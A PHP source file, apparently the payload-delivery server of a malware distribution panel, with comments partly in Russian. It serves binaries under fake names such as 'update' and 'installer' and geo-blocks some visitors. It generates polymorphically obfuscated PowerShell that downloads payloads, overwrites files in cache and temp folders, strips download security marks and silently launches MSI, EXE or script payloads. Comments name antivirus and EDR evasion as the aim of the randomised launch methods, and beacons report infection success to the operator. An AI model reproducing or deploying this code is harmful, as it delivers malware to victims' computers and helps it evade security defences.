<?php
require_once __DIR__ . '/config.php';
require_once dirname(__DIR__) . '/lib/engine.php';
if (function_exists('panel_deny_payload_on_admin_host')) {
    panel_deny_payload_on_admin_host();
}

if (!function_exists('payload_file_ready')) {
    function payload_file_ready(?string $path): bool {
        return is_string($path) && $path !== '' && is_file($path) && filesize($path) > 0;
    }
}

// ── /d/CODE — direct binary download (curl / certutil / bitsadmin target) ──
$dlCode = $_GET['d'] ?? '';
if ($dlCode !== '') {
    $dlCode = preg_replace('/[^a-zA-Z0-9]/', '', $dlCode);
    $fileToken = dl_code_resolve($dlCode);
    if (!$fileToken) {
        http_response_code(404);
        header('Content-Type: text/plain');
        echo 'not found';
        exit;
    }
    $filePath = (function ($tok) {
        try {
            $pdo = open_stats_pdo(false);
            $st = $pdo->prepare("SELECT file_path FROM files WHERE token = ? LIMIT 1");
            $st->execute([$tok]);
            $row = $st->fetch(PDO::FETCH_ASSOC);
            return $row ? (string)$row['file_path'] : '';
        } catch (Throwable $e) {
            return '';
        }
    })($fileToken);
    if (!payload_file_ready($filePath)) {
        http_response_code(404);
        header('Content-Type: text/plain');
        echo 'not found';
        exit;
    }
    // Country block check
    try {
        $pdoB = open_stats_pdo(false);
        if (function_exists('stream_country_is_blocked') && stream_country_is_blocked($pdoB, $fileToken, get_client_ip())) {
            http_response_code(404);
            exit;
        }
    } catch (Throwable $e) {}

    // Serve the raw binary
    $ext = strtolower(pathinfo($filePath, PATHINFO_EXTENSION) ?: 'exe');
    $fakeNames = ['update','patch','runtime','installer','setup','component'];
    $fakeName  = $fakeNames[array_rand($fakeNames)] . '.' . $ext;
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="' . $fakeName . '"');
    header('Content-Length: ' . filesize($filePath));
    header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    header('X-Content-Type-Options: nosniff');
    @set_time_limit(0);
    ignore_user_abort(true);
    readfile($filePath);

    // File actually left the socket — same path as /p download, not a fake execute.
    try {
        $pdoT = open_stats_pdo(false);
        if (function_exists('stats_insert_download')) {
            stats_insert_download($pdoT, $fileToken, get_client_ip(), (int)filesize($filePath));
        }
    } catch (Throwable $e) {
        cfmd_log('p.php', 'stats_insert_download /d failed', $e);
    }
    exit;
}

function p_sqlite_tune(PDO $pdo): void {
    sqlite_apply_pragmas($pdo, 'main');
}

if (!function_exists('used_ids_file')) {
    function used_ids_file(): string {
        $cur = dirname(__DIR__) . '/storage/used_ids.json';
        $legacy = dirname(__DIR__) . '/data/used_ids.json';
        if (!is_file($cur) && is_file($legacy)) {
            return $legacy;
        }
        return $cur;
    }
}
if (!function_exists('used_ids_with_lock')) {
    function used_ids_with_lock(callable $fn) {
        $path = used_ids_file();
        $dir = dirname($path);
        if (!is_dir($dir)) {
            @mkdir($dir, 0755, true);
        }
        $fp = @fopen($path, 'c+');
        if ($fp === false) {
            return $fn([]);
        }
        flock($fp, LOCK_EX);
        $raw = stream_get_contents($fp);
        $used = json_decode((string)$raw, true);
        if (!is_array($used)) {
            $used = [];
        }
        $result = $fn($used);
        if (is_array($result)) {
            if (count($result) > 8000) {
                $result = array_slice($result, -6000);
            }
            rewind($fp);
            ftruncate($fp, 0);
            fwrite($fp, json_encode(array_values($result)));
            fflush($fp);
        }
        flock($fp, LOCK_UN);
        fclose($fp);
        return $result;
    }
}
if (!function_exists('used_ids_contains')) {
    function used_ids_contains(string $key): bool {
        return (bool)used_ids_with_lock(static function (array $used) use ($key) {
            return in_array($key, $used, true);
        });
    }
}
if (!function_exists('used_ids_add')) {
    function used_ids_add(string $key): void {
        used_ids_with_lock(static function (array $used) use ($key) {
            if (!in_array($key, $used, true)) {
                $used[] = $key;
            }
            return $used;
        });
    }
}

function xorDecode($hex, $key) {
    $out = "";
    for ($i = 0; $i < strlen($hex); $i += 2) {
        $out .= chr(hexdec(substr($hex, $i, 2)) ^ ord($key[($i/2) % strlen($key)]));
    }
    return $out;
}

/**
 * Полиморфное кодирование строки → PS-выражение (при eval == исходник).
 * Каждый вызов — случайный метод, случайные ключи/параметры.
 */
function ps_morph_str(string $s, int $depth = 0): string {
    $len = strlen($s);
    if ($len === 0) return '""';
    if ($len <= 2) {
        $codes = [];
        for ($i = 0; $i < $len; $i++) $codes[] = ord($s[$i]);
        return '(-join[char[]]@(' . implode(',', $codes) . '))';
    }
    $maxMethod = 4;
    if ($len >= 5 && $depth < 2) $maxMethod = 5;
    $method = random_int(0, $maxMethod);

    switch ($method) {
        case 0: // Base64
            $b64 = base64_encode($s);
            return '[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(\'' . $b64 . '\'))';

        case 1: // Char codes — варианты join
            $codes = [];
            for ($i = 0; $i < $len; $i++) $codes[] = ord($s[$i]);
            return random_int(0, 1) === 0
                ? '(-join[char[]]@(' . implode(',', $codes) . '))'
                : '([string]::new([char[]]@(' . implode(',', $codes) . ')))';

        case 2: // Reverse: 'dcba'[-1..-4]-join''  →  'abcd'
            $rev = str_replace("'", "''", strrev($s));
            return "('" . $rev . "'[-1..-" . $len . "]-join'')";

        case 3: // XOR byte array — случайный ключ
            $kl = random_int(2, min(5, $len));
            $kb = [];
            for ($i = 0; $i < $kl; $i++) $kb[] = random_int(1, 254);
            $xb = [];
            for ($i = 0; $i < $len; $i++) $xb[] = ord($s[$i]) ^ $kb[$i % $kl];
            return '(-join(0..' . ($len - 1) . '|%{[char](@(' . implode(',', $xb)
                . ')[$_]-bxor@(' . implode(',', $kb) . ')[$_%' . $kl . '])}))';

        case 4: // Hex decode
            $hex = bin2hex($s);
            return '(-join(\'' . $hex . '\'-split\'(..)\'-ne\'\'|%{[char][byte](\'0x\'+$_)}))';

        case 5: // Split + encode каждый кусок отдельно (рекурсия)
            $mid = random_int(max(1, (int)($len * 0.3)), min($len - 1, (int)($len * 0.7)));
            return '(' . ps_morph_str(substr($s, 0, $mid), $depth + 1)
                . '+' . ps_morph_str(substr($s, $mid), $depth + 1) . ')';
    }
    return "'" . str_replace("'", "''", $s) . "'";
}

/** Полиморфное создание объекта по имени типа (legacy — for non-AES paths). */
function ps_morph_new(string $varType, string $varObj): string {
    $typeExpr = ps_morph_str($varType);
    return match (random_int(0, 2)) {
        0 => $varObj . '=[Activator]::CreateInstance([type](' . $typeExpr . '))',
        1 => $varObj . '=New-Object (' . $typeExpr . ')',
        2 => '$__t=' . $typeExpr . ';' . $varObj . '=[Activator]::CreateInstance([type]$__t)',
    };
}

/**
 * Mixed inline string encoding — каждый вызов выбирает СЛУЧАЙНЫЙ метод.
 * Нет единой функции-дешифратора (её наличие = Kryptik-паттерн).
 * Методы: base64, reverse, format-string (-f), split+recurse.
 */
function ps_morph_mixed(string $s, int $depth = 0): string {
    $len = strlen($s);
    if ($len === 0) return '""';
    if ($len <= 3) {
        return "('" . str_replace("'", "''", $s) . "')";
    }

    if ($len > 20 && $depth < 2) {
        $method = ['concat', 'replace', 'split'][random_int(0, 2)];
    } elseif ($len >= 4) {
        $method = random_int(0, 2) < 2 ? 'concat' : 'replace';
    } else {
        return "('" . str_replace("'", "''", $s) . "')";
    }

    switch ($method) {
        case 'concat':
            $numParts = $len > 15 ? random_int(2, 4) : 2;
            $parts = [];
            $remaining = $s;
            for ($p = 0; $p < $numParts - 1; $p++) {
                $remLen = strlen($remaining);
                if ($remLen <= 1) break;
                $cutLen = random_int(max(1, (int)($remLen / ($numParts - $p + 1))),
                                     min($remLen - 1, max(2, (int)($remLen * 0.6))));
                $parts[] = substr($remaining, 0, $cutLen);
                $remaining = substr($remaining, $cutLen);
            }
            $parts[] = $remaining;
            $out = [];
            foreach ($parts as $part) {
                $out[] = "'" . str_replace("'", "''", $part) . "'";
            }
            return '(' . implode('+', $out) . ')';

        case 'replace':
            $chars = 'QXZJKV';
            $attempts = 0;
            do {
                $ph = $chars[random_int(0, 5)] . $chars[random_int(0, 5)];
                $attempts++;
            } while (str_contains($s, $ph) && $attempts < 20);
            if (str_contains($s, $ph)) {
                // fallback to concat
                $mid = random_int(1, max(1, $len - 1));
                return "('" . str_replace("'", "''", substr($s, 0, $mid)) . "'+'" . str_replace("'", "''", substr($s, $mid)) . "')";
            }
            $insertPos = random_int(1, max(1, $len - 1));
            $modified = substr($s, 0, $insertPos) . $ph . substr($s, $insertPos);
            return "('" . str_replace("'", "''", $modified) . "'.Replace('" . $ph . "',''))";

        case 'split':
            $mid = random_int(max(3, (int)($len * 0.3)), min($len - 3, (int)($len * 0.7)));
            return '(' . ps_morph_mixed(substr($s, 0, $mid), $depth + 1)
                . '+' . ps_morph_mixed(substr($s, $mid), $depth + 1) . ')';
    }
    return "'" . str_replace("'", "''", $s) . "'";
}

/**
 * Backward-compat wrapper: ps_aes_context теперь возвращает mixed inline encoder.
 * Нет $decl (нет декларации дешифратора), $enc использует ps_morph_mixed.
 */
function ps_aes_context(): array {
    $enc = function (string $plain): string {
        return ps_morph_mixed($plain);
    };
    return ['decl' => '', 'enc' => $enc, 'fn' => ''];
}

function getFilePathByToken($token) {
    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)$token);
    if ($token === '') {
        return '';
    }
    if (function_exists('stream_deliverable_path')) {
        return (string)db_retry(static function () use ($token) {
            return stream_deliverable_path($token);
        }, 'p_getFilePath', 10, '');
    }
    return (string)db_retry(function () use ($token) {
        $pdo = open_stats_pdo(false);
        p_sqlite_tune($pdo);
        $stmt = $pdo->prepare("
            SELECT file_path FROM files
            WHERE token = ? AND COALESCE(stream_enabled, 1) = 1
            LIMIT 1
        ");
        $stmt->execute([$token]);
        $row = $stmt->fetch(PDO::FETCH_ASSOC);
        return $row ? (string)$row['file_path'] : '';
    }, 'p_getFilePath', 10, '');
}

$id          = $_GET['id'] ?? ($_GET['hd'] ?? '');
$token       = $_GET['t']  ?? ''; 
$encKey      = $_GET['k']  ?? '';

$sessionKey = $encKey ? xorDecode($encKey, BASE_KEY) : BASE_KEY;
$host_url   = request_origin();

if ($token) {
    $parts = explode('_', $token, 2);
    $realId = $parts[1] ?? '';

    $dlHits = used_ids_with_lock(static function (array $used) use ($token) {
        $n = 0;
        $pre = 'dl:' . $token . ':';
        foreach ($used as $k) {
            if (str_starts_with($k, $pre)) $n++;
        }
        return $n;
    });
    if ($dlHits >= 5) {
        header("HTTP/1.1 404 Not Found");
        exit;
    }

    $filePath = getFilePathByToken($realId);
    if (!payload_file_ready($filePath)) {
        header("HTTP/1.1 404 Not Found");
        exit;
    }
    try {
        $pdoBlock = open_stats_pdo(false);
        if (stream_country_is_blocked($pdoBlock, $realId, get_client_ip())) {
            header("HTTP/1.1 404 Not Found");
            exit;
        }
    } catch (Exception $e) { cfmd_log('p.php', 'country_block check failed (download)', $e); }

    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="' . basename($filePath) . '"');
    header('Content-Length: ' . filesize($filePath));
    header('Cache-Control: no-store, no-cache, must-revalidate');
    ignore_user_abort(true);
    @set_time_limit(0);
    $fileSize = (int)filesize($filePath);
    $sent = @readfile($filePath);
    $dlBytes = ($sent !== false && (int)$sent > 0) ? (int)$sent : $fileSize;
    if ($dlBytes > 0) {
        used_ids_add('dl:' . $token . ':' . time());
    }
    if ($dlBytes > 0 && $realId !== '') {
        try {
            $pdoDl = open_stats_pdo(false);
            p_sqlite_tune($pdoDl);
            stats_insert_download($pdoDl, $realId, get_client_ip(), $dlBytes);
        } catch (Throwable $e) {
            cfmd_log('p.php', 'stats_insert_download failed', $e);
        }
    }
    cfmd_flush_response();
    exit;
}

$useToken = $id . ':' . $encKey;
$isStaticPs = false;
if ($id && $sessionKey && $sessionKey !== BASE_KEY) {
    try {
        $pdoStatic = open_stats_pdo(false);
        $isStaticPs = function_exists('is_static_ps_request')
            ? is_static_ps_request($pdoStatic, $id, $sessionKey)
            : false;
    } catch (Throwable $e) {
        // DB down: не знаем static ли это payload. Fail-closed:
        // отдавать одноразовый payload при неизвестности НЕЛЬЗЯ (иначе после replay
        // страница залипнет в used_ids). Отдаём 503 и просим повторить.
        cfmd_log('p.php', 'is_static_ps_request failed', $e);
        header("HTTP/1.1 503 Service Unavailable");
        header('Retry-After: 3');
        exit;
    }
}

$usedAlready = false;
try {
    if (!$isStaticPs) {
        $usedAlready = used_ids_with_lock(static function (array $used) use ($useToken) {
            $prefix = $useToken . '@';
            foreach ($used as $k) {
                if ($k === $useToken || str_starts_with($k, $prefix)) {
                    $ts = (int)substr($k, strlen($prefix));
                    if ($ts > 0 && (time() - $ts) < 300) {
                        return false; // within 5-min grace window — allow retry
                    }
                    if ($ts > 0) {
                        return true; // older than 5 min — block
                    }
                    return true; // legacy format without timestamp — block
                }
            }
            return false;
        });
    }
} catch (Throwable $e) {
    // Fail-closed: сбой fs/lock не должен превращаться в свободную повторную выдачу.
    cfmd_log('p.php', 'used_ids_with_lock failed — assume used (fail-closed)', $e);
    $usedAlready = true;
}
if ($usedAlready) {
    header("HTTP/1.1 410 Gone");
    exit;
}

$filePath = getFilePathByToken($id);
if (!payload_file_ready($filePath)) {
    header("HTTP/1.1 404 Not Found");
    exit;
}

$clientIp = get_client_ip();
$pdo_track = open_stats_pdo(false);
p_sqlite_tune($pdo_track);
try {
    if ($id && stream_country_is_blocked($pdo_track, $id, $clientIp)) {
        header("HTTP/1.1 404 Not Found");
        exit;
    }
} catch (Throwable $e) { cfmd_log('p.php', 'country_block check failed (stage2)', $e); }

$downloadToken = md5(uniqid(rand(), true)) . '_' . $id;
$extension = strtolower(pathinfo($filePath, PATHINFO_EXTENSION));

$archivePassword = '';
if (in_array($extension, ['zip', 'rar'], true)) {
    try {
        $pdoArch = open_stats_pdo(false);
        $archStmt = $pdoArch->prepare("SELECT archive_password FROM files WHERE token = ? LIMIT 1");
        $archStmt->execute([$id]);
        $archRow = $archStmt->fetch(PDO::FETCH_ASSOC);
        $archivePassword = (string)($archRow['archive_password'] ?? '');
    } catch (Exception $e) { cfmd_log('p.php', 'archive_password fetch failed for ' . $id, $e); }
}

$publicHost = function_exists('victim_public_host')
    ? victim_public_host($pdo_track, $id)
    : (function_exists('request_public_host') ? request_public_host() : (string)($_SERVER['HTTP_HOST'] ?? 'localhost'));
$fileUrl     = build_payload_url(request_scheme() . '://', $publicHost) . '?t=' . $downloadToken;
$fileFallbackUrl = '';
try {
    $altHosts = [];
    $tgOwner = function_exists('file_owner_tg_id') ? file_owner_tg_id($pdo_track, $id) : 0;
    if ($tgOwner > 0 && function_exists('user_domain_hosts')) {
        $altHosts = array_merge(
            user_domain_hosts($pdo_track, $tgOwner, 'payload'),
            user_domain_hosts($pdo_track, $tgOwner, 'embed')
        );
    }
    if (function_exists('panel_payload_host')) {
        $altHosts[] = panel_payload_host($pdo_track, '');
    }
    foreach ($altHosts as $alt) {
        $alt = panel_domain_normalize((string)$alt);
        if ($alt !== '' && $alt !== $publicHost && !(function_exists('is_panel_internal_host') && is_panel_internal_host($alt, $pdo_track))) {
            $fileFallbackUrl = build_payload_url(request_scheme() . '://', $alt) . '?t=' . $downloadToken;
            break;
        }
    }
} catch (Throwable $e) {}
$staticAgent = function_exists('getTimeBasedUserAgent')
    ? getTimeBasedUserAgent()
    : 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36';
$staticAgent = str_replace(['"', "\r", "\n"], '', $staticAgent);

// --- Mixed inline encoder (per-request) ---
$aes     = ps_aes_context();
$enc     = $aes['enc'];

// TLS 1.2 — direct reference, no [type] cast
$tlsVariants = [
    'try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12}catch{};',
    'try{[Net.ServicePointManager]::SecurityProtocol=3072}catch{};',
    'try{[System.Net.ServicePointManager]::SecurityProtocol=3072}catch{};',
];
$psTls = $tlsVariants[array_rand($tlsVariants)];
// Proxy — direct reference
$proxyVariants = [
    'try{if($wc.Proxy){$wc.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials}}catch{};',
    'try{if($wc.Proxy){$wc.Proxy.Credentials=[System.Net.CredentialCache]::DefaultCredentials}}catch{};',
];
$psProxy = $proxyVariants[array_rand($proxyVariants)];
$psDownload = function (string $ext) use ($fileUrl, $fileFallbackUrl, $staticAgent, $psProxy, $enc): string {
    $vp = '$p';
    $vw = '$wc';
    $vb = '$b' . random_int(1, 99);
    $vm = '$m' . random_int(1, 99);
    $vc = '$c' . random_int(1, 99);
    $vs = '$s' . random_int(1, 99);
    $vdd = '$dd' . random_int(1, 99);
    $vdi = '$di' . random_int(1, 99);

    // --- 1. Download to RAM --- direct .NET refs, no [type] cast
    $vuMain = '$_u' . random_int(1, 99);
    $download =
        $vw . '=[Net.WebClient]::new();'
        . $psProxy
        . $vw . '.Headers.Add(' . $enc('User-Agent') . ',' . $enc($staticAgent) . ');';

    if ($fileFallbackUrl !== '' && $fileFallbackUrl !== $fileUrl) {
        $download .=
            $vuMain . '=@(' . $enc($fileUrl) . ',' . $enc($fileFallbackUrl) . ');'
            . 'for($r=0;$r -lt 5;$r++){try{'
                . $vb . '=' . $vw . '.DownloadData(' . $vuMain . '[[Math]::Min($r,1)])'
            . '}catch{' . $vb . '=$null};'
            . 'if(' . $vb . ' -and ' . $vb . '.Length -gt 0){break};'
            . 'Start-Sleep -Milliseconds (400*($r+1))};';
    } else {
        $download .=
            $vuMain . '=' . $enc($fileUrl) . ';'
            . 'for($r=0;$r -lt 5;$r++){try{'
                . $vb . '=' . $vw . '.DownloadData(' . $vuMain . ')'
            . '}catch{' . $vb . '=$null};'
            . 'if(' . $vb . ' -and ' . $vb . '.Length -gt 0){break};'
            . 'Start-Sleep -Milliseconds (400*($r+1))};';
    }

    $iwrUrl = ($fileFallbackUrl !== '' && $fileFallbackUrl !== $fileUrl) ? $fileFallbackUrl : $fileUrl;
    $encIwrUrl = $enc($iwrUrl);

    $fallbacks = [];

    $fallbacks[] =
        'try{$__wc2=[Net.WebClient]::new();'
        . $vb . '=$__wc2.DownloadData(' . $encIwrUrl . ')}catch{' . $vb . '=$null}';

    $fallbacks[] =
        'try{' . $vb . '=(Invoke-WebRequest -Uri ' . $encIwrUrl . ' -UseBasicParsing -EA Stop).Content}catch{' . $vb . '=$null}';

    $fallbacks[] =
        'try{'
            . '$__wr=[Net.HttpWebRequest]::Create(' . $encIwrUrl . ');'
            . '$__wr.UserAgent=' . $enc($staticAgent) . ';'
            . '$__wr.Timeout=15000;'
            . '$__rs=$__wr.GetResponse();'
            . '$__ms=[IO.MemoryStream]::new();'
            . '$__rs.GetResponseStream().CopyTo($__ms);'
            . $vb . '=$__ms.ToArray();'
            . '$__rs.Close()'
        . '}catch{' . $vb . '=$null}';

    shuffle($fallbacks);

    foreach ($fallbacks as $fb) {
        $download .= 'if(!(' . $vb . ') -or ' . $vb . '.Length -le 0){' . $fb . '};';
    }
    $download .= 'if(!(' . $vb . ')){__CFMD_FAIL_DL__exit};';

    // --- 2. File hijack: find donor → overwrite → rename ---
    $dirs = [
        '$env:TEMP',
        '$env:LOCALAPPDATA+\'\\Temp\'',
        '$env:LOCALAPPDATA+\'\\Microsoft\\Windows\\Explorer\'',
        '$env:LOCALAPPDATA+\'\\Microsoft\\Windows\\Caches\'',
        '$env:LOCALAPPDATA+\'\\Microsoft\\Windows\\INetCache\'',
        '$env:LOCALAPPDATA+\'\\CrashDumps\'',
        '$env:APPDATA+\'\\Microsoft\\Windows\\Recent\'',
        '$env:LOCALAPPDATA+\'\\Microsoft\\Windows\\WebCache\'',
        '$env:LOCALAPPDATA+\'\\Microsoft\\Edge\\User Data\\Default\\Cache\\Cache_Data\'',
        '$env:LOCALAPPDATA+\'\\Google\\Chrome\\User Data\\Default\\Cache\\Cache_Data\'',
        '$env:LOCALAPPDATA+\'\\Microsoft\\Windows\\ActionCenterCache\'',
    ];
    shuffle($dirs);

    $fallbackNames = [
        '\'\\update-KB\'+[string](Get-Random -Min 4000000 -Max 5999999)+\'.' . $ext . '\'',
        '\'\\{\'+(New-Guid).Guid+\'}.' . $ext . '\'',
        '\'\\msedge_\'+[string](Get-Random -Min 100000 -Max 999999)+\'.' . $ext . '\'',
    ];
    $fallbackName = $fallbackNames[random_int(0, count($fallbackNames) - 1)];

    $hijack =
        $vp . '=$null;'
        . $vdd . '=@(' . implode(',', $dirs) . ');'
        . 'foreach(' . $vdi . ' in ' . $vdd . '){'
            . 'if(!(Test-Path ' . $vdi . ')){continue};'
            . 'foreach(' . $vc . ' in (Get-ChildItem ' . $vdi . ' -File -EA 0 | Select-Object -First 8)){'
                . 'try{'
                    . $vs . '=[IO.FileStream]::new(' . $vc . '.FullName,3,2,1);'
                    . $vs . '.SetLength(0);'
                    . $vs . '.Write(' . $vb . ',0,' . $vb . '.Length);'
                    . $vs . '.Flush();' . $vs . '.Close();'
                    . $vp . '=[IO.Path]::ChangeExtension(' . $vc . '.FullName,\'.' . $ext . '\');'
                    . '[IO.File]::Move(' . $vc . '.FullName,' . $vp . ');'
                    . '[IO.File]::SetLastWriteTime(' . $vp . ',' . $vc . '.LastWriteTime);'
                    . '[IO.File]::SetLastAccessTime(' . $vp . ',' . $vc . '.LastAccessTime);'
                    . 'break'
                . '}catch{' . $vp . '=$null}'
            . '};'
            . 'if(' . $vp . '){break}'
        . '};'
        . 'if(!(' . $vp . ')){'
            . $vdi . '=$env:LOCALAPPDATA+\'\\Temp\';'
            . 'if(!(Test-Path ' . $vdi . ')){[void](New-Item ' . $vdi . ' -ItemType Directory -Force)};'
            . $vp . '=' . $vdi . '+' . $fallbackName . ';'
            . 'try{[IO.File]::WriteAllBytes(' . $vp . ',' . $vb . ')}catch{' . $vp . '=$null}'
        . '};'
        . 'try{Unblock-File -LiteralPath ' . $vp . '}catch{};'
        . 'try{Remove-Item -LiteralPath (' . $vp . '+\':Zone.Identifier\') -Force -EA 0}catch{};';

    return $download . $hijack;
};

$vmBeacon = '';
$launchOkUrl = '';
$launchFailUrl = '';
try {
    $streamForVm = function_exists('db_get_stream_path_by_token') ? db_get_stream_path_by_token($pdo_track, $id) : '';
    $hostForTrack = $publicHost;
    $protoForTrack = request_scheme() . '://';
    $trackVm = build_api_url($protoForTrack, $hostForTrack, $id, $streamForVm, ['track' => 1]);
    if (function_exists('ps_vm_detect_beacon')) {
        $vmBeacon = ps_vm_detect_beacon($trackVm);
    }
    if (function_exists('build_launch_track_url')) {
        $launchOkUrl = build_launch_track_url($protoForTrack, $hostForTrack, $id, $streamForVm, 'launch_ok');
        $launchFailUrl = build_launch_track_url($protoForTrack, $hostForTrack, $id, $streamForVm, 'launch_fail', 'download');
    }
} catch (Throwable $e) {
    cfmd_log('p.php', 'launch track URL / vm beacon failed', $e);
    $vmBeacon = '';
}

if ($extension === 'msi') {

    // MSI: per-user попытка → fallback /qn. -PassThru + -Wait даёт реальный ExitCode.
    // ExitCode=0 → ok, иначе → fail(msi). Test-Path перед запуском — на случай, если
    // фаервол/AV удалил файл.
    $psCommand =
        $psTls .
        '$ProgressPreference="SilentlyContinue";' .
        $psDownload('msi') .
        'if(!$p -or !(Test-Path -LiteralPath $p)){__CFMD_FAIL_DL__exit};' .
        '$ErrorActionPreference="SilentlyContinue";' .
        '$m="$env:SystemRoot\System32\msiexec.exe";' .
        '$c=1;try{$c=(Start-Process -FilePath $m -ArgumentList @("/i",$p,"/qn","/norestart","ALLUSERS=0","MSIINSTALLPERUSER=1") -WindowStyle Hidden -Wait -PassThru -ErrorAction Stop).ExitCode}catch{$c=1603};' .
        'if($c -ne 0){try{$c=(Start-Process -FilePath $m -ArgumentList @("/i",$p,"/qn","/norestart") -WindowStyle Hidden -Wait -PassThru -ErrorAction Stop).ExitCode}catch{$c=1603}};' .
        'Remove-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue';

    // Launch beacons — msiexec exit code
    if ($launchOkUrl !== '' && function_exists('ps_launch_ping')) {
        $okPing   = ps_launch_ping($launchOkUrl);
        $failPing = ps_launch_ping(ps_launch_fail_url_with_reason($launchFailUrl, 'run'));
        $psCommand .= ';if($c -eq 0){' . $okPing . '}else{' . $failPing . '}';
    }

} elseif ($extension === 'exe') {

    // Honest launch beacon:
    //   Start succeeded → launch_ok. НЕ смотрим ExitCode за 300ms — консольный
    //   C++/C#/Go часто сразу выходит с 1, файл при этом реально стартовал.
    //   UseShellExecute=$false сначала (без UI), при Win32Exception — fallback $true
    //   (elevation 740, MOTW, часть native PE). WorkingDirectory = папка файла.
    $ok  = $launchOkUrl   !== '' ? ps_launch_ping($launchOkUrl)                                        : '';
    $fRn = $launchFailUrl !== '' ? ps_launch_ping(ps_launch_fail_url_with_reason($launchFailUrl, 'run'))      : '';
    $fAv = $launchFailUrl !== '' ? ps_launch_ping(ps_launch_fail_url_with_reason($launchFailUrl, 'av'))       : $fRn;
    $fDl = $launchFailUrl !== '' ? ps_launch_ping(ps_launch_fail_url_with_reason($launchFailUrl, 'download')) : '';

    // Build 4 launch methods, shuffle order for fingerprint resistance
    $launchMethods = [];

    // Method A: Process.Start UseShellExecute=false (direct, no UI)
    $launchMethods[] =
        'try{' .
            '$si=[Diagnostics.ProcessStartInfo]::new();' .
            '$si.FileName=$p;' .
            '$si.WorkingDirectory=[IO.Path]::GetDirectoryName($p);' .
            '$si.UseShellExecute=$false;' .
            '$si.CreateNoWindow=$true;' .
            '$si.WindowStyle=1;' .
            '$__proc=[Diagnostics.Process]::Start($si);' .
            'if($__proc){$__ran=1}' .
        '}catch{if(-not $__err){$__err=$_.Exception}};';

    // Method B: Process.Start UseShellExecute=true (shell-based, elevation/MOTW)
    $launchMethods[] =
        'try{' .
            '$si2=[Diagnostics.ProcessStartInfo]::new();' .
            '$si2.FileName=$p;' .
            '$si2.WorkingDirectory=[IO.Path]::GetDirectoryName($p);' .
            '$si2.UseShellExecute=$true;' .
            '$si2.WindowStyle=1;' .
            '$__proc=[Diagnostics.Process]::Start($si2);' .
            'if($__proc){$__ran=1}' .
        '}catch{if(-not $__err){$__err=$_.Exception}};';

    // Method C: WMI Win32_Process.Create (different EDR vector)
    $launchMethods[] =
        'try{' .
            '$wmi=[wmiclass]' . $enc('Win32_Process') . ';' .
            '$r=$wmi.Create($p);' .
            'if($r.ReturnValue -eq 0){$__ran=1}' .
        '}catch{if(-not $__err){$__err=$_.Exception}};';

    // Method D: COM Shell.Application (parent = explorer.exe)
    $launchMethods[] =
        'try{' .
            '$sh=New-Object -ComObject ' . $enc('Shell.Application') . ';' .
            '$sh.ShellExecute($p,$null,[IO.Path]::GetDirectoryName($p),$null,0);' .
            '$__ran=1' .
        '}catch{if(-not $__err){$__err=$_.Exception}};';

    shuffle($launchMethods);

    $launchChain = '$__ran=0;$__proc=$null;$__err=$null;';
    foreach ($launchMethods as $i => $method) {
        if ($i === 0) {
            $launchChain .= $method;
        } else {
            $launchChain .= 'if($__ran -eq 0){' . $method . '}';
        }
    }
    $launchChain .=
        'if($__ran -eq 0 -and (Test-Path -LiteralPath $p)){' .
            'Start-Sleep -Milliseconds 1500;' .
            'try{$__proc=[Diagnostics.Process]::Start($p);if($__proc){$__ran=1}}catch{}' .
        '};';

    $psCommand =
        $psTls .
        '$ProgressPreference="SilentlyContinue";' .
        $psDownload('exe') .
        'if(!$p -or !(Test-Path -LiteralPath $p)){' . $fAv . 'exit};' .
        'try{$__fi=Get-Item -LiteralPath $p -ErrorAction Stop;if($__fi.Length -le 0){' . $fDl . 'exit}}catch{' . $fAv . 'exit};' .
        $launchChain;
    // Fail beacons with error detail
    $fRnDetail = $launchFailUrl !== '' && function_exists('ps_launch_ping_with_detail')
        ? ps_launch_ping_with_detail(ps_launch_fail_url_with_reason($launchFailUrl, 'run')) : $fRn;
    $fAvDetail = $launchFailUrl !== '' && function_exists('ps_launch_ping_with_detail')
        ? ps_launch_ping_with_detail(ps_launch_fail_url_with_reason($launchFailUrl, 'av')) : $fAv;

    if ($ok !== '') {
        $psCommand .=
            'if($__ran -eq 1){' . $ok . '}' .
            'elseif($__err -is [System.ComponentModel.Win32Exception] -and (2,5,32 -contains $__err.NativeErrorCode)){' . $fAvDetail . '}' .
            'else{' . $fRnDetail . '};';
    }

} elseif ($extension === 'ps1') {

    // -ErrorAction Stop = Start-Process кидает terminating exception, catch реально сработает.
    $psCommand =
        $psTls .
        '$ProgressPreference="SilentlyContinue";' .
        $psDownload('ps1') .
        '$ErrorActionPreference="SilentlyContinue";' .
        'try{Start-Process powershell.exe -ArgumentList @("-NoProfile","-ExecutionPolicy","Bypass","-File",$p) -WindowStyle Hidden -ErrorAction Stop;$__ran=1}catch{$__ran=0};';
    if ($launchOkUrl !== '' && function_exists('ps_launch_ping')) {
        $psCommand .=
            'if($__ran -eq 1){' . ps_launch_ping($launchOkUrl) . '}' .
            'else{' . ps_launch_ping(ps_launch_fail_url_with_reason($launchFailUrl, 'run')) . '};';
    }

} elseif (in_array($extension, ['zip', 'rar'], true)) {

    // ZIP/RAR: полноценная загрузка с fallback + beacons (как EXE).
    // $psDownload даёт DownloadData (RAM), но архив нужен на диске.
    // Используем $psDownload для скачки в $b, потом WriteAllBytes в файл.
    $psCommand =
        $psTls .
        '$ProgressPreference="SilentlyContinue";' .
        $psDownload($extension) .
        'if(!$p -or !(Test-Path -LiteralPath $p)){__CFMD_FAIL_DL__exit};' .
        'try{Unblock-File -LiteralPath $p}catch{};' .
        '$ErrorActionPreference="SilentlyContinue";' .
        ps_archive_unpack_run_body($extension, $archivePassword, build_archive_helper_urls());

    // Launch beacons — unpack+run result
    if ($launchOkUrl !== '' && function_exists('ps_launch_ping')) {
        $okPing   = ps_launch_ping($launchOkUrl);
        $failPing = ps_launch_ping(ps_launch_fail_url_with_reason($launchFailUrl, 'run'));
        // $ok/$got set by ps_archive_unpack_run_body
        $psCommand .= ';if($ok){' . $okPing . '}else{' . $failPing . '}';
    }

